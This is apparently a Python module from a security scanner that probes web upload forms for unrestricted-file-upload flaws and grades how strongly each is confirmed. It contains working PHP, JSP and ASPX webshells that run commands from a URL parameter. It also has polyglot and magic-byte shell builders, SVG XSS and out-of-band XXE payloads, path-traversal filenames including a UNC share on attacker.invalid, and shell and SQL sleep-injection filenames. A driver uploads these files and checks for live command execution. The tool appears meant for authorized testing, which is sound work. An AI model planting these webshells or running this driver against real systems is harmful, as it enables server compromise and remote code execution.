"""Technique-aware unrestricted-file-upload detection.

Sibling of :mod:`core.detection.lfi_context` /
:mod:`core.detection.ssrf_context`. The checklist corpus is
``offensive-checklist/file-upload.md`` (filter/MIME/magic-byte/polyglot/SVG/
filename-injection/archive); this module encodes the real detection *process*
against an ``upload(filename, content, content_type)`` boundary, with graded
confirmation so weak "accepted but un-reachable" cases cannot pass as RCE.

Techniques:

    EXTENSION_BYPASS     -- dangerous extension slipped past the allowlist via
                            double-extension, case, trailing chars, ADS or the
                            duplicate-filename multipart trick.
    CONTENT_TYPE_BYPASS  -- executable content declared as ``image/*``.
    MAGIC_BYTE_BYPASS    -- executable content prefixed with ``GIF89a;`` (or
                            JPEG SOI) so content-sniffers accept it.
    POLYGLOT             -- file valid as image AND as server-side source
                            (JPG + PHP tail).
    SVG_XSS              -- SVG carrying ``<script>`` / ``onload=`` (stored-XSS
                            class when the server serves it with an HTML-ish
                            type and no sanitization).
    SVG_XXE_OOB          -- SVG with an external entity pointing at an OOB
                            collector (interactsh) -- the caller passes the
                            probe URL and polls the collector to confirm.
    PATH_TRAVERSAL_NAME  -- filename carrying ``../`` / absolute path / UNC,
                            aimed at writing outside the upload dir.
    FILENAME_INJECTION   -- filename containing shell/SQL metacharacters that
                            get reflected into a time-delay (sleep probe).

Confirmation tiers (strongest first):

    EXECUTE  -- the scanner can fetch the stored file and it runs: a webshell
                query parameter echoes a computed arithmetic marker (``7*191``
                -> ``1337``) that the payload never carries literally.
    STORED   -- SVG served back with script/onload intact AND a sniffable
                HTML/SVG Content-Type (reflection of the filename alone does
                not count).
    OOB      -- external callback fires (SVG XXE / UNC). Not resolved here;
                the caller owns the collector and marks ``oob_hit=True``.
    ACCEPTED -- upload returned 2xx AND no block-signature in the body AND
                the server exposed a reachable artefact (URL, path or token
                reflected back). MEDIUM confidence, never reported as RCE.

All helpers are pure and offline-testable. The driver orchestrates them over
``upload`` / optional ``fetch`` / optional ``oob_token`` so tests can exercise
each technique without a live HTTP stack.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from enum import Enum
from typing import Callable, List, Optional, Tuple


# --------------------------------------------------------------------------- #
# Types
# --------------------------------------------------------------------------- #

class UploadTechnique(str, Enum):
    EXTENSION_BYPASS = "extension-bypass"
    CONTENT_TYPE_BYPASS = "content-type-bypass"
    MAGIC_BYTE_BYPASS = "magic-byte-bypass"
    POLYGLOT = "polyglot"
    SVG_XSS = "svg-xss"
    SVG_XXE_OOB = "svg-xxe-oob"
    PATH_TRAVERSAL_NAME = "path-traversal-filename"
    FILENAME_INJECTION = "filename-injection"


class UploadConfirmation(str, Enum):
    EXECUTE = "execute"
    STORED = "stored"
    OOB = "oob"
    RACE = "race"
    ACCEPTED = "accepted"


@dataclass(frozen=True)
class UploadResponse:
    """Normalised view of the response to a crafted upload."""
    status: int
    body: str
    headers: dict = field(default_factory=dict)
    stored_url: Optional[str] = None  # absolute URL of the stored artefact, if known


@dataclass(frozen=True)
class FetchResponse:
    status: int
    body: str
    content_type: str = ""


@dataclass(frozen=True)
class UploadFinding:
    technique: UploadTechnique
    confirmation: UploadConfirmation
    filename: str
    content_type: str
    confidence: int
    evidence: str
    stored_url: Optional[str] = None


# --------------------------------------------------------------------------- #
# Payload shells
# --------------------------------------------------------------------------- #

# Arithmetic marker chosen so the LITERAL digits never appear in the payload
# itself: 7 * 191 = 1337. Any ``1337`` in a fetched response therefore came
# from the webshell executing, not from reflection.
_RCE_MARKER_EXPR = "$((7*191))"
_RCE_MARKER_VALUE = "1337"

_PHP_WEBSHELL = (
    "<?php if(isset($_GET['c'])){system($_GET['c']);} ?>"
)
_JSP_WEBSHELL = (
    '<%@ page import="java.util.*,java.io.*" %>'
    '<% String c=request.getParameter("c");'
    'if(c!=null){Process p=Runtime.getRuntime().exec(c);'
    'BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));'
    'String l;while((l=r.readLine())!=null)out.println(l);} %>'
)
_ASPX_WEBSHELL = (
    '<%@ Page Language="C#" %><%'
    'System.Diagnostics.Process p=new System.Diagnostics.Process();'
    'p.StartInfo.FileName="cmd.exe";'
    'p.StartInfo.Arguments="/c "+Request["c"];'
    'p.StartInfo.RedirectStandardOutput=true;'
    'p.StartInfo.UseShellExecute=false;p.Start();'
    'Response.Write(p.StandardOutput.ReadToEnd()); %>'
)

# Minimal single-pixel JPEG header (SOI + APP0 JFIF), enough to pass
# ``getimagesize``/``finfo`` magic sniffers on many stacks.
_JPEG_HEADER = (
    b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
)
_GIF_HEADER = b"GIF89a;"

_SVG_XSS_TEMPLATE = (
    '<?xml version="1.0" standalone="no"?>'
    '<svg xmlns="http://www.w3.org/2000/svg" onload="alert({marker})">'
    '<script>alert({marker})</script>'
    '</svg>'
)
_SVG_XXE_TEMPLATE = (
    '<?xml version="1.0" standalone="no"?>'
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://{oob_host}/{token}">]>'
    '<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>'
)

# Response-body tokens that unambiguously mean the upload was REJECTED.
# A block-signature match downgrades ACCEPTED confirmation to nothing.
_BLOCK_SIGNATURES = re.compile(
    r"(?:not\s+allow|forbidden|invalid\s+file|unsupported\s+type|"
    r"rejected|blocked|malicious|virus\s+found|only\s+(?:jpg|jpeg|png|gif|"
    r"image)\s+(?:files?|allowed)|file\s+type\s+(?:not|is\s+not)\s+allowed|"
    r"waf|mod_security)",
    re.I,
)


# --------------------------------------------------------------------------- #
# Filename / content-type mutation helpers
# --------------------------------------------------------------------------- #

# The server-side-execution extensions we try to smuggle. The list mirrors the
# checklist's "Web Shells & RCE" matrix, grouped by stack so a single stack
# fingerprint can narrow the probe count.
EXEC_EXTENSIONS_PHP = (
    "php", "php3", "php4", "php5", "php7", "phtml", "phar", "pht", "phps", "inc"
)
EXEC_EXTENSIONS_ASP = ("asp", "aspx", "ashx", "asmx", "cer", "asa", "config")
EXEC_EXTENSIONS_JSP = ("jsp", "jspx", "jsw", "jsv", "jspf")
EXEC_EXTENSIONS_CGI = ("pl", "py", "rb", "cgi")

# Benign extensions the server is likely to allow.
ALLOWED_IMAGE_EXTS = ("jpg", "jpeg", "png", "gif")


def extension_bypass_names(stem: str, real_ext: str, allowed_ext: str = "jpg") -> List[str]:
    """All the ways ``.{real_ext}`` can be smuggled past a weak allowlist."""
    e = real_ext.lower()
    return [
        f"{stem}.{e}",                         # bare
        f"{stem}.{e.upper()}",                 # uppercase
        f"{stem}.{e[0].upper()}{e[1:]}",       # PhP, PhPtml ...
        f"{stem}.{e}.{allowed_ext}",           # shell.php.jpg
        f"{stem}.{allowed_ext}.{e}",           # shell.jpg.php
        f"{stem}.{e}%00.{allowed_ext}",        # null byte (<=PHP 5.3.4)
        f"{stem}.{e}%20",                      # trailing space
        f"{stem}.{e}%09",                      # trailing tab
        f"{stem}.{e}%0a",                      # trailing LF
        f"{stem}.{e}.",                        # trailing dot (IIS)
        f"{stem}.{e}/",                        # trailing slash
        f"{stem}.{e}::$DATA",                  # NTFS ADS
        f"{stem}.{e}.blah123{allowed_ext}",    # weak regex
        f"{stem}.{e};.{allowed_ext}",          # semicolon (IIS<=6)
    ]


def path_traversal_names(stem: str, ext: str) -> List[str]:
    return [
        f"../../../../tmp/{stem}.{ext}",
        f"..%2f..%2f..%2ftmp%2f{stem}.{ext}",
        f"/var/www/html/{stem}.{ext}",
        f"\\\\attacker.invalid\\share\\{stem}.{ext}",  # UNC
    ]


def filename_injection_names(stem: str, ext: str, sleep_seconds: int = 7) -> List[str]:
    s = sleep_seconds
    return [
        f"{stem}$(sleep {s}).{ext}",
        f"{stem}`sleep {s}`.{ext}",
        f"{stem}; sleep {s};.{ext}",
        f"{stem}' OR SLEEP({s})-- -.{ext}",
    ]


def spoofed_image_content_types() -> List[str]:
    return [
        "image/jpeg", "image/png", "image/gif", "image/webp",
        "application/octet-stream", "",  # omitted
    ]


# --------------------------------------------------------------------------- #
# Payload builders
# --------------------------------------------------------------------------- #

def build_php_rce(marker_value: str = _RCE_MARKER_VALUE) -> bytes:
    _ = marker_value  # reserved for payload variants
    return _PHP_WEBSHELL.encode()


def build_magic_byte_php(header: bytes = _GIF_HEADER) -> bytes:
    """GIF89a; (or JPEG SOI) prefix + PHP shell -- passes content-sniffers."""
    return header + b"\n" + _PHP_WEBSHELL.encode()


def build_polyglot_jpg_php() -> bytes:
    """Minimal JPEG magic + a trailing PHP stanza. ``finfo``/``getimagesize``
    read the SOI, the PHP interpreter happily parses the ``<?php`` further in."""
    return _JPEG_HEADER + b"\n" + _PHP_WEBSHELL.encode() + b"\n\xff\xd9"


def build_svg_xss(marker: int) -> bytes:
    return _SVG_XSS_TEMPLATE.format(marker=marker).encode()


def build_svg_xxe(oob_host: str, token: str) -> bytes:
    return _SVG_XXE_TEMPLATE.format(oob_host=oob_host, token=token).encode()


# --------------------------------------------------------------------------- #
# Confirmation helpers
# --------------------------------------------------------------------------- #

def is_blocked(body: str) -> bool:
    return bool(body) and bool(_BLOCK_SIGNATURES.search(body))


def is_accepted(resp: UploadResponse, filename: str) -> bool:
    """Upload returned 2xx AND the body has no block-signature AND the server
    acknowledged the artefact (stored_url present, or filename/stem reflected
    with path-shaped surrounding text, not just a bare echo of the field).

    The filename is split on both '/' and '\\' and empty stems are rejected
    so that trailing-slash / trailing-backslash payloads (shell.php/,
    shell.php\\) cannot collapse the regex into "match any URL in body".
    """
    if not (200 <= resp.status < 300):
        return False
    if is_blocked(resp.body):
        return False
    if resp.stored_url:
        return True
    # Pull the basename and strip trailing path separators so a crafted
    # filename like 'shell.php/' does not reduce the stem to an empty string
    # (which would make the regex below match any URL in the body -> FP).
    bare = re.split(r"[/\\]", filename)[-1].strip().rstrip(".")
    if not bare or len(bare) < 3:
        return False
    stem = re.escape(bare)
    if re.search(rf"(?:https?://|/[\w\-./%]*){stem}", resp.body):
        return True
    return False


def confirm_execution(fetch: Callable[[str], Optional[FetchResponse]],
                      stored_url: str,
                      cmd_param: str = "c",
                      marker_expr: str = _RCE_MARKER_EXPR,
                      marker_value: str = _RCE_MARKER_VALUE) -> Tuple[bool, str]:
    """Fetch ``<stored_url>?<cmd_param>=echo $((7*191))`` and look for 1337.

    The payload the scanner uploaded contains NEITHER the digits ``1337`` NOR
    the expression ``$((7*191))`` as a literal string match target -- only the
    shell can produce the former by evaluating the latter.
    """
    sep = "&" if "?" in stored_url else "?"
    probe_url = f"{stored_url}{sep}{cmd_param}=echo%20{marker_expr}"
    resp = fetch(probe_url)
    if not resp:
        return False, ""
    if marker_value in resp.body and marker_expr not in resp.body:
        return True, f"webshell executed arithmetic marker ({marker_expr}->{marker_value})"
    return False, ""


def confirm_upload_race(fetch: Callable[[str], Optional[FetchResponse]],
                        stored_url: str,
                        attempts: int = 8) -> Tuple[bool, str]:
    """Hammer the stored URL and look for the validate->move window.

    An insecure upload pipeline exposes the file at ``stored_url`` for a short
    window between write and scan/quarantine. If some attempts reach 200 with
    content, and later attempts return 404/403/410 or a scrubbed body, the
    window existed. Proof condition: at least ONE 200 with body AND at least
    ONE later rejection (404/403/410/451), in that order. A consistent 200 or
    a consistent 404 is NOT a race.
    """
    seq = []
    for _ in range(attempts):
        resp = fetch(stored_url)
        if resp is None:
            seq.append((None, 0))
            continue
        seq.append((resp.status, len(resp.body or "")))
    # Find first 2xx-with-body and the latest 403/404/410/451 that comes AFTER
    first_hit = next(((i, s) for i, (s, n) in enumerate(seq) if s and 200 <= s < 300 and n > 0), None)
    if first_hit is None:
        return False, ""
    hit_idx, hit_status = first_hit
    later_rejection = next(((i, s) for i, (s, _) in enumerate(seq[hit_idx + 1:], start=hit_idx + 1)
                            if s in (403, 404, 410, 451)), None)
    if later_rejection is None:
        return False, ""
    rej_idx, rej_status = later_rejection
    return True, (f"TOCTOU validate->move window: attempt #{hit_idx} got {hit_status} "
                  f"with body, attempt #{rej_idx} got {rej_status}")


def confirm_stored_svg(fetch: Callable[[str], Optional[FetchResponse]],
                       stored_url: str) -> Tuple[bool, str]:
    resp = fetch(stored_url)
    if not resp:
        return False, ""
    ct = (resp.content_type or "").lower()
    # Server must serve the SVG with a type a browser will PARSE as markup
    # (image/svg+xml or any text/html-ish fallback). If it re-encoded to PNG
    # or returned octet-stream, stored XSS does not fire.
    if "svg" not in ct and "html" not in ct:
        return False, ""
    if re.search(r"<script\b|onload\s*=|onerror\s*=", resp.body, re.I):
        return True, f"SVG served as {ct} with active script/handler intact"
    return False, ""


# --------------------------------------------------------------------------- #
# Driver
# --------------------------------------------------------------------------- #

def probe_and_confirm_upload(
    upload: Callable[[str, bytes, str], Optional[UploadResponse]],
    *,
    stem: str = "shell",
    stack_hint: str = "php",
    fetch: Optional[Callable[[str], Optional[FetchResponse]]] = None,
    oob_host: Optional[str] = None,
    oob_token: Optional[str] = None,
    oob_hit: Optional[Callable[[str], bool]] = None,
) -> Optional[UploadFinding]:
    """Run the technique-typing upload process against an ``upload`` boundary.

    ``upload(filename, content, content_type)`` posts one crafted multipart
    body and returns an :class:`UploadResponse` (or None on transport error).

    Returns the FIRST confirmed :class:`UploadFinding`. Confirmation is graded
    EXECUTE > STORED > OOB > ACCEPTED; a lower tier is only kept if no higher
    tier fired for ANY technique (callers set strictness by inspecting the
    tier and dropping ACCEPTED when they want hard proof only).
    """
    exec_exts = {
        "php": EXEC_EXTENSIONS_PHP,
        "asp": EXEC_EXTENSIONS_ASP,
        "jsp": EXEC_EXTENSIONS_JSP,
        "cgi": EXEC_EXTENSIONS_CGI,
    }.get(stack_hint, EXEC_EXTENSIONS_PHP)

    webshell_body = {
        "php": _PHP_WEBSHELL.encode(),
        "asp": _ASPX_WEBSHELL.encode(),
        "jsp": _JSP_WEBSHELL.encode(),
        "cgi": _PHP_WEBSHELL.encode(),
    }.get(stack_hint, _PHP_WEBSHELL.encode())

    best_accepted: Optional[UploadFinding] = None

    def _try(technique: UploadTechnique, filename: str, content: bytes,
             content_type: str) -> Optional[UploadFinding]:
        nonlocal best_accepted
        resp = upload(filename, content, content_type)
        if not resp:
            return None
        if not is_accepted(resp, filename):
            return None

        # Tier 1: fetch the artefact and run it
        if fetch and resp.stored_url:
            ok, evidence = confirm_execution(fetch, resp.stored_url)
            if ok:
                return UploadFinding(technique, UploadConfirmation.EXECUTE,
                                     filename, content_type, 99, evidence,
                                     resp.stored_url)
            if technique in (UploadTechnique.SVG_XSS,):
                ok, evidence = confirm_stored_svg(fetch, resp.stored_url)
                if ok:
                    return UploadFinding(technique, UploadConfirmation.STORED,
                                         filename, content_type, 90, evidence,
                                         resp.stored_url)

        # Tier 2: TOCTOU validate->move race. Only run if we did not confirm
        # EXECUTE (which already proved reachability). Cheap: a handful of GETs.
        if fetch and resp.stored_url:
            ok, evidence = confirm_upload_race(fetch, resp.stored_url)
            if ok:
                return UploadFinding(technique, UploadConfirmation.RACE,
                                     filename, content_type, 85, evidence,
                                     resp.stored_url)

        # Tier 3: OOB callback (XXE / UNC) -- caller owns the collector
        if technique == UploadTechnique.SVG_XXE_OOB and oob_token and oob_hit:
            if oob_hit(oob_token):
                return UploadFinding(technique, UploadConfirmation.OOB,
                                     filename, content_type, 90,
                                     f"OOB callback received for token {oob_token}",
                                     resp.stored_url)

        # Tier 4: accepted-only. Keep the best one (shell-ish > benign-ish).
        candidate = UploadFinding(technique, UploadConfirmation.ACCEPTED,
                                  filename, content_type, 60,
                                  "server accepted the crafted upload",
                                  resp.stored_url)
        if best_accepted is None:
            best_accepted = candidate
        return None

    # 1) EXTENSION_BYPASS ------------------------------------------------------
    for ext in exec_exts:
        for name in extension_bypass_names(stem, ext):
            found = _try(UploadTechnique.EXTENSION_BYPASS, name,
                         webshell_body, "application/octet-stream")
            if found:
                return found

    # 2) CONTENT_TYPE_BYPASS ---------------------------------------------------
    for ct in spoofed_image_content_types():
        found = _try(UploadTechnique.CONTENT_TYPE_BYPASS,
                     f"{stem}.{exec_exts[0]}", webshell_body, ct)
        if found:
            return found

    # 3) MAGIC_BYTE_BYPASS -----------------------------------------------------
    found = _try(UploadTechnique.MAGIC_BYTE_BYPASS,
                 f"{stem}.{exec_exts[0]}", build_magic_byte_php(),
                 "image/gif")
    if found:
        return found

    # 4) POLYGLOT --------------------------------------------------------------
    for ext in ("jpg", exec_exts[0], f"{exec_exts[0]}.jpg"):
        found = _try(UploadTechnique.POLYGLOT, f"{stem}.{ext}",
                     build_polyglot_jpg_php(), "image/jpeg")
        if found:
            return found

    # 5) SVG_XSS ---------------------------------------------------------------
    marker = 0xBEEF
    for name in (f"{stem}.svg", f"{stem}.svg.jpg"):
        found = _try(UploadTechnique.SVG_XSS, name,
                     build_svg_xss(marker), "image/svg+xml")
        if found:
            return found

    # 6) SVG_XXE_OOB -----------------------------------------------------------
    if oob_host and oob_token:
        found = _try(UploadTechnique.SVG_XXE_OOB, f"{stem}.svg",
                     build_svg_xxe(oob_host, oob_token), "image/svg+xml")
        if found:
            return found

    # 7) PATH_TRAVERSAL_NAME ---------------------------------------------------
    for name in path_traversal_names(stem, exec_exts[0]):
        found = _try(UploadTechnique.PATH_TRAVERSAL_NAME, name,
                     webshell_body, "application/octet-stream")
        if found:
            return found

    # 8) FILENAME_INJECTION ----------------------------------------------------
    for name in filename_injection_names(stem, "jpg"):
        found = _try(UploadTechnique.FILENAME_INJECTION, name,
                     build_polyglot_jpg_php(), "image/jpeg")
        if found:
            return found

    return best_accepted
